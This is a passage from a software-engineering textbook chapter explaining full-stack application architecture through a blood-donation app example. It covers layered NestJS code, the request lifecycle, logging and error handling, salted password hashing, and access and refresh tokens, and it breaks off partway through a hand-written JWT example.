# Chapter 9: How a Full-Stack Application Fits Together

Up to now you have studied the pieces one at a time: the computer, the network, the terminal, the languages, the data structures and the files of a project. A real product is all of these pieces working together. When a hospital worker in Lahore taps "Request O− blood" in BloodBridge, a Flutter app, a NestJS API, a PostgreSQL database, a Redis server, a job queue, Firebase Cloud Messaging and dozens of donors' phones all take part in less than two seconds. If any one of them is slow, misconfigured or insecure, the whole feature fails.

Junior developers usually know how to build one layer. Senior developers know how the layers fit, where each piece of logic belongs, what happens when one piece breaks, and how the system behaves when ten users become ten thousand. This is called **software architecture**, and it is also the subject of the **system design interview**, which most mid-level and senior job interviews include.

This chapter gives you the whole map. We start with the simplest picture, one client talking to one server, and add one building block at a time: layers, authentication, configuration, file storage, queues, caches, rate limits, logs, scaling, reliability and security. We finish by designing the NOX live monitoring system from scratch, the way you would in an interview.

**What you will learn in this chapter**

- The client–server model and why the server must never trust the client
- Every building block of a modern system and the job each one does
- Monoliths, microservices and the modular monolith, and how to choose
- Layered architecture: controllers, services and repositories
- The full lifecycle of one request, from a tap on a phone to the database and back
- Authentication and authorisation: registration, password hashing, access and refresh tokens, roles and ownership checks
- Environments, configuration and secrets
- File uploads and object storage with S3 and pre-signed URLs
- Background jobs and queues with BullMQ and Redis
- Caching layers, cache invalidation and rate limiting
- Logs, metrics and traces
- Scaling: vertical vs horizontal, stateless servers and load balancers
- Reliability: health checks, timeouts, retries, backups
- Security fundamentals and the OWASP Top 10
- A step-by-step method for system design, and a full worked design of NOX

> **Analogy:** Throughout this chapter we will use one picture: **a large hospital**. Patients (users) arrive at the **reception desk** (load balancer), which sends them to any free **doctor** (API server). Every doctor reads and writes the same **records room** (database). A **whiteboard** at the nurses' station holds facts needed every few minutes, so nobody walks to the records room for them (cache). Blood samples go into a **lab tray** and are tested later by lab staff (job queue and workers). X-ray films are kept in a separate **film archive** (object storage). A **security guard** checks every visitor's ID badge (authentication) and which wards it opens (authorisation). Keep this hospital in mind; every new building block has a place in it.

## 9.1 Client–server architecture

### The basic model

Almost every application you will build follows the **client–server** model. A **client** is a program that asks for something. A **server** is a program that waits for requests and answers them. You met this in Chapter 2: the browser sends an HTTP request and a server sends back a response.

```text
   CLIENTS (many)                         SERVER (one logical service)
 ┌──────────────────┐
 │ Flutter app      │──┐
 └──────────────────┘  │   HTTPS request   ┌──────────────┐    ┌───────────┐
 ┌──────────────────┐  ├──────────────────►│  NestJS API  │───►│ PostgreSQL│
 │ Next.js website  │──┤                   │              │◄───│           │
 └──────────────────┘  │◄──────────────────│              │    └───────────┘
 ┌──────────────────┐  │   JSON response   └──────────────┘
 │ Admin dashboard  │──┘
 └──────────────────┘
```

> **The problem it solved:** In the 1960s and 1970s, computing was **centralised**: one large mainframe did all the work, and users sat at "dumb" terminals that could only show text. In the 1980s cheap personal computers appeared, and each PC worked alone with its own copy of the data, which quickly went out of date. The **client–server** model, popular from the late 1980s, combined the best of both: the shared data and rules live on a server, while each user's own computer runs a client that provides a friendly interface. The web (1990s) and mobile apps (2008 onwards) are both client–server systems.

### Who does what

| Part | Runs on | Its job | In your stack |
|---|---|---|---|
| **Client** | The user's phone or browser | Show the interface, collect input, call the API | Flutter, Next.js, React |
| **Server** (backend, API) | Machines you control | Enforce the rules, talk to the database and other services | NestJS, FastAPI |
| **Database** | Machines you control | Store data safely and permanently | PostgreSQL |

> **Difference:** **frontend vs backend.** The **frontend** is the part the user sees and touches: screens, buttons, forms. It runs on the user's device. The **backend** is the part the user never sees: the API, the business rules, the database. It runs on your servers. A **full-stack** developer builds both and, just as importantly, the connection between them.

> **Difference:** **thin client vs thick client.** A **thin client** does little more than display what the server sends; a classic server-rendered website is thin. A **thick client** has a lot of logic of its own: it keeps state, works offline, validates forms and draws complex screens. Flutter apps and React single-page apps are thick clients. Thick clients feel faster, but they duplicate some logic that must still be enforced on the server.

### The trust boundary: never trust the client

This is the most important rule of the whole chapter. The client runs on a device **you do not control**. A user can modify your Flutter app, intercept its traffic, or skip the app entirely and send requests with `curl`. Anything the client sends can be fake.

```text
   UNTRUSTED                         │            TRUSTED
   (the user's device)               │            (your servers)
                                     │
   Flutter app, browser, curl,       │   NestJS API ─► PostgreSQL
   a hacker's script                 │   validates everything that
                                     │   crosses this line
                          trust boundary
```

So every check that matters must happen on the server:

- The Flutter form checks that the blood group is valid, **and** the API checks it again.
- The app hides the "Delete request" button from normal users, **and** the API refuses the delete if the user is not the owner or an admin.
- The app computes "you can donate again in 12 days", **and** the API refuses to record a donation inside the 90-day cooldown.

> **Key idea:** Validation on the client is for **user experience** (quick feedback). Validation on the server is for **correctness and security**. You always need the server one; the client one is a bonus.

> **Common mistake:** Sending the price, the user's role or the user's ID from the client and trusting it. A request body such as `{ "userId": 17, "role": "admin" }` is a gift to an attacker. The server must take the user's identity from the verified token, and the role from its own database, never from the request body.

> **In one line:** Clients ask and display; servers decide and store; and the server never trusts anything the client sends.

## 9.2 The building blocks of a modern system

A small app needs only a client, an API and a database. As it grows, you add more building blocks, each solving one specific problem. You do not need all of them on day one. Knowing what each one is for tells you **when** to add it.

| Building block | Problem it solves | Hospital picture | Typical tools |
|---|---|---|---|
| **Web frontend** | Users on laptops and phones' browsers | Waiting-room screens | Next.js, React |
| **Mobile app** | Native features: GPS, camera, push | The patient's own card | Flutter |
| **DNS** | Turns `api.bloodbridge.pk` into an IP address | The hospital's street address | Cloudflare, Route 53 |
| **CDN** | Serves static files close to users | Branch clinics in every city | Cloudflare, Vercel Edge |
| **Load balancer** | Spreads requests over many servers | The reception desk | Nginx, AWS ALB, Railway |
| **API server** | Business rules and data access | Doctors | NestJS, FastAPI |
| **Database** | Permanent, consistent storage | The records room | PostgreSQL |
| **Cache** | Fast answers to repeated questions | The whiteboard | Redis |
| **Object storage** | Large files: images, PDFs, videos | The film archive | AWS S3, Cloudflare R2 |
| **Queue and workers** | Slow work done later, with retries | The lab tray and lab staff | BullMQ + Redis |
| **Real-time server** | Live two-way updates | The hospital's intercom | Socket.IO |
| **Third-party services** | Things you should not build yourself | Outside specialists | FCM, Google Maps, OpenAI, SMS, email |
| **Observability** | Seeing what the system is doing | Patient monitors on every bed | Logs, metrics, Sentry |

### The whole BloodBridge system

Here is BloodBridge as it would look with a few thousand active users. Read it from top to bottom: requests flow down, answers flow back up.

```text
        ┌─────────────────┐            ┌──────────────────┐
        │ Flutter app     │            │ Next.js admin    │
        │ (donors, staff) │            │ (hospital desks) │
        └────────┬────────┘            └────────┬─────────┘
                 │ HTTPS + WebSocket            │ HTTPS
                 └──────────────┬───────────────┘
                                ▼
                       ┌─────────────────┐
                       │  DNS + CDN      │  static files served here
                       └────────┬────────┘
                                ▼
                       ┌─────────────────┐
                       │  Load balancer  │  TLS ends here
                       └───┬─────────┬───┘
                           ▼         ▼
                  ┌────────────┐ ┌────────────┐
                  │ NestJS API │ │ NestJS API │  identical, stateless
                  │ instance 1 │ │ instance 2 │  copies
                  └──┬───┬───┬─┘ └─┬───┬───┬──┘
                     │   │   │     │   │   │
       ┌─────────────┘   │   └──┬──┘   │   └─────────────┐
       ▼                 ▼      ▼      ▼                 ▼
 ┌────────────┐   ┌──────────────┐  ┌──────────────┐  ┌──────────┐
 │ PostgreSQL │   │    Redis     │  │  S3 bucket   │  │ OpenAI,  │
 │ + PostGIS  │   │ cache, rate  │  │ donor cards, │  │ Maps,    │
 │ (primary)  │   │ limits, jobs │  │ ID photos    │  │ SMS      │
 └─────┬──────┘   └──────┬───────┘  └──────────────┘  └──────────┘
       │ replicates      │ jobs
       ▼                 ▼
 ┌────────────┐   ┌──────────────┐        ┌─────────────────────┐
 │ Read       │   │ BullMQ       │───────►│ Firebase Cloud      │
 │ replica    │   │ workers      │  push  │ Messaging ─► phones │
 └────────────┘   └──────────────┘        └─────────────────────┘
```

> **Real-world example:** When a hospital creates an urgent O− request in BloodBridge, the API saves it in **PostgreSQL**, uses **PostGIS** to find eligible donors within 10 km, and puts one "notify donors" job on the **BullMQ** queue in **Redis**. It then answers the hospital within about 100 ms. A **worker** process picks up the job and sends push notifications through **FCM**. Donor ID photos are stored in **S3**, not in the database. Every block in the diagram has a reason to exist.

> **Tip:** Draw this diagram for every project you build, even small ones. Put it in the README. It is the fastest way to explain a system to a new teammate, a client or an interviewer, and it often reveals a missing piece (no backups, no queue for slow work) before it becomes a production problem.

> **In one line:** A modern system is a client, an API and a database, plus extra building blocks that you add only when a specific problem appears.

> **Looking ahead:** PostgreSQL keeps absorbing jobs that used to need a separate building block. Extensions and features already let it store vectors for AI search (pgvector), run job queues, hold JSON documents and do full-text search. Expect more small and medium teams to start with "just Postgres" for these needs and to add Redis, a search engine or a vector database only when measurements show they need one. The diagram above will still be right; several boxes in it may simply live inside one database at first. What to learn now: learn PostgreSQL deeply, including indexes, JSON columns and transactions, before you learn a specialised store for each problem.

## 9.3 Monolith, microservices and the modular monolith

Once you know the building blocks, the next question is how to divide your **own** backend code. There are three main shapes.

### The monolith

A **monolith** is one application, in one codebase, deployed as one unit. All features (users, donors, requests, notifications) run in the same process and share one database.

```text
┌──────────────────────────────────────────┐
│          bloodbridge-api (one app)       │
│  ┌────────┐ ┌────────┐ ┌──────────────┐  │
│  │ users  │ │ donors │ │ requests     │  │
│  └────────┘ └────────┘ └──────────────┘  │
│  ┌──────────────┐ ┌───────────────────┐  │
│  │ notifications│ │ auth              │  │
│  └──────────────┘ └───────────────────┘  │
└───────────────────┬──────────────────────┘
                    ▼
              ┌───────────┐
              │ PostgreSQL│
              └───────────┘
```

Monoliths are simple to build, test, run and deploy. A function call between two features takes nanoseconds and cannot fail because of the network. A transaction can update users and requests together. Most successful companies started as monoliths, and many still are.

The problems appear when a monolith grows large without discipline: every part calls every other part, a change in one feature breaks another, the test suite takes 40 minutes, and 50 developers block each other on every deploy. This is called a **big ball of mud**.

### Microservices

> **The problem it solved:** In the 2000s, very large companies such as Amazon and later Netflix had monoliths so big that hundreds of engineers could not change them safely or quickly. They split their systems into many small services, each owned by one team, with its own database, communicating over the network. The word **microservices** became popular around 2014, especially after an article by James Lewis and Martin Fowler. The goal was organisational as much as technical: let many teams deploy independently.

```text
                    ┌──────────────┐
                    │ API gateway  │
                    └──┬────┬────┬─┘
             ┌─────────┘    │    └─────────┐
             ▼              ▼              ▼
      ┌────────────┐ ┌────────────┐ ┌──────────────┐
      │ users svc  │ │ donors svc │ │ notify svc   │
      └─────┬──────┘ └─────┬──────┘ └──────┬───────┘
            ▼              ▼               ▼
         ┌─────┐        ┌─────┐       ┌─────────┐
         │ DB  │        │ DB  │       │ queue   │
         └─────┘        └─────┘       └─────────┘
```

Microservices bring real costs. Every call between services is a network call that can be slow or fail. You need service discovery, distributed tracing, retries, versioned APIs between services, and a way to keep data consistent without one shared transaction. You now deploy and monitor ten things instead of one.

### The modular monolith

A **modular monolith** is one deployable application whose code is divided into strict **modules** with clear boundaries. Each module owns its own data and exposes a small public interface; other modules may only use that interface. You get the simplicity of one deployment and the clean boundaries of services. If one module later needs to become its own service, the boundary is already there.

NestJS is built for this. Each feature is a `@Module`, and a module only shares what it lists in `exports`:

```typescript
// src/donors/donors.module.ts
import { Module } from "@nestjs/common";
import { DonorsController } from "./donors.controller";
import { DonorsService } from "./donors.service";
import { DonorsRepository } from "./donors.repository";

@Module({
  controllers: [DonorsController],
  providers: [DonorsService, DonorsRepository], // private to this module
  exports: [DonorsService],                     // the ONLY thing other modules may use
})
export class DonorsModule {}
```

```typescript
// src/requests/requests.module.ts
import { Module } from "@nestjs/common";
import { DonorsModule } from "../donors/donors.module";
import { RequestsService } from "./requests.service";

@Module({
  imports: [DonorsModule],     // gives access to DonorsService, not DonorsRepository
  providers: [RequestsService],
})
export class RequestsModule {}
```

| | Monolith | Modular monolith | Microservices |
|---|---|---|---|
| Deploy units | 1 | 1 | Many |
| Calls between features | Function calls | Function calls through module interfaces | Network calls (HTTP, gRPC, messages) |
| Transactions across features | Easy | Easy | Hard (sagas, outbox pattern) |
| Team size it suits | 1–10 | 1–50 | Many teams |
| Operational cost | Low | Low | High |
| Main risk | Big ball of mud | Boundaries ignored over time | Distributed complexity |

> **Difference:** **monolith vs microservices.** A monolith is one program you deploy as a whole; microservices are many small programs, each deployed and scaled on its own, talking over the network. Microservices solve **team scaling** problems at the cost of **distributed system** problems. For a solo developer or a small team, a modular monolith is almost always the right choice.

> **Common mistake:** Splitting a new project into microservices from day one "because Netflix does it". You end up with a **distributed monolith**: services that cannot be deployed separately because they all depend on each other's exact data, but now every call goes over the network. Start with a well-structured modular monolith, and extract a service only when you have a concrete reason, such as one part needing very different scaling (for example, ScamShield's AI analysis) or a separate team.

> **Real-world example:** ScamShield AI is a sensible small split. The Flutter app talks to a **Python/FastAPI** service because the AI and text-processing libraries are best in Python. If the product later adds user accounts, payments and history, those could live in a NestJS modular monolith, which calls the FastAPI service only for "analyse this message". Two services with a clear reason, not ten without one.

> **In one line:** Start with a modular monolith; split out a service only when a real team or scaling need forces you to.

> **From the past:** In March 2023 the **Prime Video** engineering team at Amazon published a blog post about a tool that checks video streams for quality problems. They had first built it as a distributed system of small serverless pieces, coordinated by AWS Step Functions and passing data through S3. It hit scaling limits well before the load they needed, and the network traffic between the pieces was expensive. They rebuilt it as a single process in which the parts call each other in memory, and reported that infrastructure costs fell by over 90%. The post was widely discussed because it came from inside Amazon, a company famous for microservices. The lesson: splitting a system has real costs, so choose the split for a measured reason, not by default.

## 9.4 Layered architecture

Inside one backend, code is organised into **layers**. Each layer has one job and talks only to the layer directly beneath it.

> **The problem it solved:** Early web applications often put everything in one file: read the HTTP request, run SQL, apply the business rule, build the HTML, all mixed together. Changing the database meant editing every page; testing a rule meant starting a web server. Layered architecture, described in many forms since the 1990s (for example in Martin Fowler's *Patterns of Enterprise Application Architecture*, 2002), separates **how data arrives**, **what the rules are**, and **how data is stored**.

```text
  HTTP request
       │
       ▼
┌──────────────────────┐  Controller layer
│ DonorsController     │  - reads params, body, user from the request
│                      │  - calls ONE service method
│                      │  - returns the response, sets status codes
└──────────┬───────────┘
           ▼
┌──────────────────────┐  Service layer (business logic)
│ DonorsService        │  - the rules: cooldown, radius, eligibility
│                      │  - knows nothing about HTTP
│                      │  - coordinates repositories and other services
└──────────┬───────────┘
           ▼
┌──────────────────────┐  Repository / data access layer
│ DonorsRepository     │  - the only place that talks to the database
│ (Prisma)             │  - returns plain objects
└──────────┬───────────┘
           ▼
      PostgreSQL
```

### The three layers in NestJS

```text
src/donors/
├── donors.module.ts         wires the layers together
├── donors.controller.ts     HTTP layer
├── donors.service.ts        business rules
├── donors.repository.ts     database access (Prisma)
├── dto/
│   ├── create-donor.dto.ts  shape and validation of incoming data
│   └── donor-response.dto.ts shape of outgoing data
└── donors.service.spec.ts   unit tests for the rules
```

```typescript
// src/donors/donors.controller.ts
import { Controller, Get, Query, UseGuards } from "@nestjs/common";
import { DonorsService } from "./donors.service";
import { SearchDonorsDto } from "./dto/search-donors.dto";
import { JwtAuthGuard } from "../auth/jwt-auth.guard";

@Controller("donors")
@UseGuards(JwtAuthGuard)                       // only logged-in users
export class DonorsController {
  constructor(private readonly donors: DonorsService) {}

  @Get("nearby")
  findNearby(@Query() query: SearchDonorsDto) { // query is validated by ValidationPipe
    return this.donors.findEligibleNearby(query.lat, query.lng, query.bloodGroup);
  }
}
```

```typescript
// src/donors/donors.service.ts
import { Injectable } from "@nestjs/common";
import { DonorsRepository } from "./donors.repository";

const COOLDOWN_DAYS = 90;
const RADIUS_KM = 10;

@Injectable()
export class DonorsService {
  constructor(private readonly repo: DonorsRepository) {}

  // Pure business logic: no HTTP objects, no SQL
  async findEligibleNearby(lat: number, lng: number, bloodGroup: string) {
    const cutoff = new Date(Date.now() - COOLDOWN_DAYS * 86_400_000);
    return this.repo.findWithinRadius({ lat, lng, radiusKm: RADIUS_KM, bloodGroup, cutoff });
  }
}
```

```typescript
// src/donors/donors.repository.ts
import { Injectable } from "@nestjs/common";
import { PrismaService } from "../prisma/prisma.service";

type RadiusQuery = { lat: number; lng: number; radiusKm: number; bloodGroup: string; cutoff: Date };

@Injectable()
export class DonorsRepository {
  constructor(private readonly prisma: PrismaService) {}

  // The ONLY place that knows about tables, columns and PostGIS
  findWithinRadius(q: RadiusQuery) {
    return this.prisma.$queryRaw`
      SELECT id, name, blood_group
      FROM donors
      WHERE blood_group = ${q.bloodGroup}
        AND (last_donation_at IS NULL OR last_donation_at < ${q.cutoff})
        AND ST_DWithin(location, ST_MakePoint(${q.lng}, ${q.lat})::geography,
                       ${q.radiusKm * 1000})
      LIMIT 50`;
  }
}
```

The tagged template `$queryRaw\`...\`` turns every `${...}` into a **query parameter**, not pasted text, so it is safe from SQL injection (section 9.15). PostGIS is explained in Chapter 29.

### Why layers pay off

- **Testing.** You can unit-test `DonorsService` with a fake repository, without a database or a web server (Chapter 10).
- **Change.** Moving from Prisma to raw SQL touches only the repository. Adding a GraphQL or Socket.IO entry point reuses the same service.
- **Reading.** A new developer knows exactly where to look: rules in services, queries in repositories.

> **Difference:** **DTO vs entity.** A **DTO** (data transfer object) describes data as it crosses the API boundary: what the client may send and what you send back. An **entity** (or model) describes data as it is stored, such as a Prisma `Donor` row. They are often similar but should not be the same object. Your `Donor` row has a `passwordHash` and a `nationalIdNumber`; your response DTO must not. Mapping entity to DTO is where you decide what leaves the server.

> **Difference:** **controller vs service.** A **controller** speaks HTTP: routes, status codes, headers, query strings. A **service** speaks the business: donors, cooldowns, requests. If your service imports anything from Express or uses `req`/`res`, logic has leaked into the wrong layer. If your controller contains `if` statements about blood groups, logic has leaked the other way.

> **Common mistake:** The **fat controller**: a controller method that is 120 lines long, runs Prisma queries directly and contains every business rule. It works until you need the same rule from a scheduled job or a WebSocket gateway, and then you copy and paste it. Keep controllers thin: read input, call one service method, return the result.

The same idea applies on the client. A Flutter app is commonly split into **presentation** (widgets), **application/state** (Riverpod notifiers), **domain** (plain Dart models and rules) and **data** (repositories that call the API with Dio). Chapter 20 builds this structure. In Next.js, keep fetching logic in `lib/api/` and keep components focused on display.

> **In one line:** Controllers handle HTTP, services hold the rules, repositories talk to the database, and each layer only calls the one below it.

## 9.5 The request lifecycle end to end

Let us follow one real request through every layer. A donor opens BloodBridge and taps "Find requests near me". Here is everything that happens.

```text
 PHONE
  1. Widget onTap ──► Riverpod notifier ──► DonorRepository (Dio)
  2. Dio interceptor adds  Authorization: Bearer <access token>
  3. DNS lookup: api.bloodbridge.pk ──► 203.0.113.10 (cached after 1st)
  4. TCP + TLS handshake (reused if the connection is still open)
  5. HTTPS request sent:  GET /v1/requests/nearby?lat=32.57&lng=74.07
 ─────────────────────────── internet ────────────────────────────────
 SERVER SIDE
  6. Load balancer: decrypts TLS, picks a healthy API instance
  7. NestJS middleware: request ID, logging, helmet, CORS
  8. Guards: JwtAuthGuard verifies the token, RolesGuard checks role
  9. Pipes: ValidationPipe checks lat/lng are numbers in range
 10. Controller ──► Service (rules) ──► Repository
 11. Redis: is there a cached answer for this area? (miss)
 12. PostgreSQL via the connection pool: index lookup, ~5 ms
 13. Service maps rows to response DTOs; result cached for 30 s
 14. Interceptor wraps the response; filter formats any error
 15. JSON response: 200 OK, ~3 KB, gzip-compressed
 ─────────────────────────── internet ────────────────────────────────
 PHONE
 16. Dio parses JSON ──► Request.fromJson ──► notifier state updated
 17. Widgets rebuild ──► Flutter draws the new list
```

Each step can fail, and each failure looks different:

| Step | What can go wrong | What the user or developer sees |
|---|---|---|
| 3 | DNS name wrong or not propagated | `SocketException: Failed host lookup` |
| 4 | Expired TLS certificate | `HandshakeException` / browser security warning |
| 6 | No healthy instances | `502 Bad Gateway` or `503 Service Unavailable` |
| 8 | Token missing or expired | `401 Unauthorized` |
| 8 | Wrong role or not the owner | `403 Forbidden` |
| 9 | Invalid input | `400 Bad Request` with field errors |
| 12 | Slow query, pool exhausted | Request takes seconds; `504 Gateway Timeout` |
| 12 | Bug in code, database down | `500 Internal Server Error` |
| 16 | Response shape changed | `type 'Null' is not a subtype of type 'String'` in Dart |

> **Key idea:** When a feature is broken, find **which step** fails before reading any code. A `401` points at step 8, a `502` at step 6, a Dart type error at step 16. Chapter 10 turns this into a full debugging method.

### A latency budget

Users feel anything slower than about 100–200 ms as "not instant". Professionals think in a **latency budget**: how the total time is spent.

| Part of the request | Typical time |
|---|---|
| DNS lookup (first time only) | 20–100 ms |
| TCP + TLS handshake (first request only) | 1–2 round trips, 50–300 ms on mobile |
| Network round trip, Pakistan to a Singapore or Frankfurt server | 80–200 ms |
| Middleware, guards, validation | under 1 ms |
| Redis lookup | under 1 ms |
| Indexed PostgreSQL query | 1–10 ms |
| Unindexed query on a large table | 100 ms to many seconds |
| Calling an external API (maps, OpenAI) | 200 ms to 10+ s |

The table explains most performance advice. Your code is rarely the slow part. The network, missing indexes and calls to other services are. Hosting the API close to your users (a region near Pakistan rather than the US) can save more time than any code optimisation.

### Middleware you can see

Here is a small Express server that shows four lifecycle pieces you will find in every production backend: a request ID, one log line per request, health checks, a single error handler and graceful shutdown. NestJS does the same things through middleware, interceptors and exception filters (Chapters 23 and 24).

```typescript
// server.ts   (npm i express pino; npm i -D @types/express)
import express from "express";
import { randomUUID } from "node:crypto";
import pino from "pino";

const logger = pino({ level: process.env.LOG_LEVEL ?? "info" });
const app = express();
app.use(express.json({ limit: "100kb" }));           // reject giant bodies early

// 1. Give every request an ID and log one line when it finishes
app.use((req, res, next) => {
  const requestId = req.header("x-request-id") ?? randomUUID();
  res.setHeader("x-request-id", requestId);          // the client can quote it in a bug report
  const start = performance.now();
  res.on("finish", () => {
    logger.info({
      requestId,
      method: req.method,
      path: req.path,
      status: res.statusCode,
      ms: Math.round(performance.now() - start),
    }, "request finished");
  });
  next();
});

// 2. Liveness and readiness checks for the load balancer
app.get("/health/live", (_req, res) => { res.json({ status: "ok" }); });
app.get("/health/ready", async (_req, res) => {
  const dbOk = true;                                 // real code: await prisma.$queryRaw`SELECT 1`
  res.status(dbOk ? 200 : 503).json({ db: dbOk ? "up" : "down" });
});

app.get("/boom", () => { throw new Error("database password is wrong"); });

// 3. One error handler: log the details, send the client something safe
app.use((err: Error, req: express.Request, res: express.Response, _next: express.NextFunction) => {
  logger.error({ err, path: req.path }, "unhandled error");
  const requestId = res.getHeader("x-request-id");
  res.status(500).json({ message: "Something went wrong", requestId });
});

const server = app.listen(3009, () => logger.info("listening on 3009"));

// 4. Graceful shutdown: stop taking new requests, finish current ones
process.on("SIGTERM", () => {
  logger.info("SIGTERM received, closing");
  server.close(() => process.exit(0));
});
```

> **Try it:** Save the file in a folder whose `package.json` has `"type": "module"`, run it with `npx tsx server.ts`, then call `curl -i localhost:3009/boom`. The client receives only `"Something went wrong"` and a request ID. The terminal shows a JSON log line with the real error and stack trace, and a second line with the same request ID, status 500 and the duration. That ID is how you connect a user's complaint to the exact log line.

> **Warning:** Never send stack traces, SQL errors or internal messages to the client. "database password is wrong" or `relation "donors" does not exist` tells an attacker about your system. Log the details on the server; return a generic message and a request ID.

> **In one line:** A request passes through the client, the network, the load balancer, middleware, guards, validation, your three layers, the database and back, and every step has its own typical failure.

## 9.6 Authentication and authorisation

Almost every app has users, and almost every security disaster involves getting users wrong. This section walks through the whole flow at the architecture level. Chapter 24 implements it fully in NestJS.

> **Difference:** **authentication vs authorisation.** **Authentication** (often written *authN*) answers "**who are you?**": proving identity with a password, a code or a token. **Authorisation** (*authZ*) answers "**what are you allowed to do?**": can this user edit this request, see this report, delete this donor? Authentication always comes first. A `401 Unauthorized` status actually means "not authenticated"; `403 Forbidden` means "authenticated, but not allowed".

> **Analogy:** At the hospital entrance, the guard checks your ID card: that is **authentication**. Your visitor badge then opens the waiting room but not the operating theatre: that is **authorisation**. A doctor's badge opens more doors than a visitor's, and a patient's badge opens only their own room.

### Registration and password storage

When a user registers, the server must store something that lets it check the password later, **without storing the password itself**.

> **The problem it solved:** Early systems stored passwords as plain text. When a database leaked, every password leaked, and because people reuse passwords, attackers could log in to their email and bank too. Systems then stored a fast **hash** (such as MD5 or SHA-1) of each password. A hash is a one-way function: easy to compute, practically impossible to reverse. But fast hashes are fast for attackers too: modern GPUs can try billions of guesses per second, and identical passwords produce identical hashes, so precomputed tables of common passwords ("rainbow tables") cracked them instantly. The answer was **slow, salted password hashing**: **bcrypt** (1999, Niels Provos and David Mazières), **scrypt** (2009, Colin Percival) and **Argon2** (winner of the Password Hashing Competition in 2015).

Two ideas make password hashing safe:

- **Salt.** A random value, different for every user, mixed into the hash. Two users with the password `pakistan123` get completely different hashes, so one cracked hash reveals nothing about the others and precomputed tables are useless.
- **Work factor.** The algorithm is deliberately slow (around 100 ms of computing). A user logging in does not notice. An attacker trying billions of guesses is slowed down by a factor of millions. Argon2 and scrypt are also **memory-hard**, which makes GPU attacks expensive.

Here is the idea with Node's built-in `scrypt`, so you can run it without installing anything:

```typescript
// password.ts   run: npx tsx password.ts   (recent Node versions also run: node password.ts)
import { randomBytes, scrypt, timingSafeEqual } from "node:crypto";
import { promisify } from "node:util";

const scryptAsync = promisify(scrypt) as (pw: string, salt: Buffer, len: number) => Promise<Buffer>;

// Store "salt:hash" in the database, never the password itself
export async function hashPassword(password: string): Promise<string> {
  const salt = randomBytes(16);                     // a new random salt per user
  const hash = await scryptAsync(password, salt, 64); // slow on purpose
  return `${salt.toString("hex")}:${hash.toString("hex")}`;
}

export async function verifyPassword(password: string, stored: string): Promise<boolean> {
  const [saltHex, hashHex] = stored.split(":");
  const expected = Buffer.from(hashHex, "hex");
  const actual = await scryptAsync(password, Buffer.from(saltHex, "hex"), expected.length);
  return timingSafeEqual(actual, expected);         // constant-time comparison
}

const stored = await hashPassword("correct horse");
console.log(await verifyPassword("correct horse", stored));    // true
console.log(await verifyPassword("wrong", stored));            // false
console.log((await hashPassword("correct horse")) === stored); // false: a different salt
```

`timingSafeEqual` compares two buffers in constant time. A normal `===` stops at the first different byte, and an attacker measuring response times very precisely could learn how many bytes matched.

In a real NestJS project you will use a library. Both store the salt and settings inside the hash string, so one column is enough:

```typescript
// npm i argon2        (recommended)
import * as argon2 from "argon2";
const hash = await argon2.hash(password);            // Argon2id with safe defaults
const ok = await argon2.verify(hash, password);      // true or false

// npm i bcrypt  &&  npm i -D @types/bcrypt        (still widely used)
import * as bcrypt from "bcrypt";
const hash2 = await bcrypt.hash(password, 12);       // 12 = cost factor (2^12 rounds)
const ok2 = await bcrypt.compare(password, hash2);
```

A bcrypt hash looks like `$2b$12$KIX...`: `2b` is the version, `12` the cost, then 22 characters of salt and 31 of hash. An Argon2 hash starts `$argon2id$v=19$m=65536,t=3,p=4$...`, recording memory, time and parallelism settings.

> **Difference:** **hashing vs encryption.** **Encryption** is two-way: with the key you can get the original back. **Hashing** is one-way: you can only compute the hash again and compare. Passwords must be **hashed**, never encrypted, because if the key leaks, every encrypted password leaks with it. Data you need to read back later, such as a stored API token for a third-party service, is encrypted.

> **Difference:** **bcrypt vs Argon2.** Both are slow, salted and safe when configured correctly. **bcrypt** is older, available everywhere, and only uses the first 72 bytes of a password. **Argon2id** is newer, memory-hard (much harder to attack with GPUs) and is the first choice in the OWASP password storage guidance. Choose Argon2id for new projects; bcrypt with cost 12 or more is still acceptable.

> **Warning:** Never write your own hashing scheme such as `sha256(password + "mysecret")`. A fast hash is the wrong tool no matter how you combine it. Use Argon2id, scrypt or bcrypt through a well-known library.

### Login and tokens

After the password is verified, the server must remember that this client is logged in, because HTTP is stateless (Chapter 2). You met the two options in section 2.13: **server-side sessions** with a cookie, or **tokens** such as JWTs. Mobile-first systems like BloodBridge usually use tokens. The professional pattern uses **two** tokens:

| | Access token | Refresh token |
|---|---|---|
| Purpose | Sent with every API request | Used only to get a new access token |
| Lifetime | Short: 5–15 minutes | Long: 7–30 days |
| Format | Usually a JWT, verified without a database lookup | A long random string (or JWT), **stored hashed in the database** |
| Sent to | Every endpoint, in `Authorization: Bearer ...` | Only `POST /auth/refresh` |
| If stolen | Useful for minutes | Can be revoked in the database |

```text
LOGIN
 App ── POST /auth/login {email, password} ─────────────► API
                                    verify Argon2 hash; create tokens;
                                    save hash(refresh) in DB
 App ◄─ {accessToken (15 min), refreshToken (30 days)} ── API
 App stores both in flutter_secure_storage

NORMAL REQUEST
 App ── GET /v1/requests  Authorization: Bearer <access> ► API
                                    verify signature + expiry: no DB call
 App ◄─ 200 OK ─────────────────────────────────────────── API

ACCESS TOKEN EXPIRED
 App ── GET /v1/requests  Bearer <expired access> ───────► API
 App ◄─ 401 Unauthorized ───────────────────────────────── API
 App ── POST /auth/refresh {refreshToken} ───────────────► API
                                    look up hash(refresh) in DB;
                                    revoke it; issue a NEW pair
 App ◄─ {new accessToken, new refreshToken} ───────────── API
 App retries the original request automatically
```

The automatic refresh-and-retry lives in one place on each client: a **Dio interceptor** in Flutter (Chapter 20) or a fetch wrapper in Next.js.

**Refresh token rotation** means every refresh returns a **new** refresh token and invalidates the old one. If an attacker steals a refresh token and uses it, the real app's next refresh presents an already-used token. The server notices this **reuse**, concludes the token was stolen, and revokes the whole family of tokens for that login, forcing a fresh login.

### What a JWT really is

A JWT is just JSON, Base64URL-encoded, plus a signature. Building one by hand with Node's crypto module shows there is no magic:

```typescript
// jwt.ts   (learning only; in production use @nestjs/jwt or the 'jose' library)
import { createHmac, timingSafeEqual } from "node:crypto";

const b64url = (data: string | Buffer) => Buffer.from(data).toString("base64url");

export function sign(payload: object, secret: string, ttlSeconds: number): string {
  const header = b64url(JSON.stringify({ alg: "HS256", typ: "JWT" }));
  const now = Math.floor(Date.now() / 1000);
  const body = b64url(JSON.stringify({ ...payload, iat: now, exp: now + ttlSeconds }));
  const signature = createHmac("sha256", secret).update(`${header}.${body}`).digest();
  return `${header}.${body}.${b64url(signature)}`;
}

export function verify(token: string, secret: string): Record<string, unknown> {
